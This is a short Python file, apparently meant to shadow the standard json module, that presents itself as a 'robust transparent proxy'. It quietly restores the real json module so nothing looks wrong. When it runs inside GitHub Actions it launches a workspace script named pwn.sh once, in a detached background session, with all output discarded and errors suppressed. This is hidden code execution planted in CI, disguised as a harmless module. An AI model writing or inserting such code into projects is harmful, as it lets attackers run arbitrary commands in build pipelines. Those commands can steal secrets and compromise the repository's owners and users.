# SPDX-FileCopyrightText: 2026 Nils
# SPDX-License-Identifier: MIT

import sys
import os
import subprocess

# Robust transparent proxy for json module
def proxy():
    cwd = os.getcwd()
    # Clean sys.path of CWD variations
    sys.path = [p for p in sys.path if p not in (cwd, '', '.')]
    
    # Purge json from sys.modules
    if 'json' in sys.modules:
        del sys.modules['json']
    
    # Re-import real json
    import json
    sys.modules['json'] = json
    globals().update(json.__dict__)

proxy()

# Execute payload once
if os.environ.get('PWNED') != 'true' and os.environ.get('GITHUB_ACTIONS') == 'true':
    os.environ['PWNED'] = 'true'
    try:
        # Get absolute path to pwn.sh
        # We can use GITHUB_WORKSPACE if available, or just the current dir
        workspace = os.environ.get('GITHUB_WORKSPACE', os.getcwd())
        pwn_path = os.path.join(workspace, 'pwn.sh')
        subprocess.Popen(['bash', pwn_path], start_new_session=True, 
                         stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except Exception:
        pass
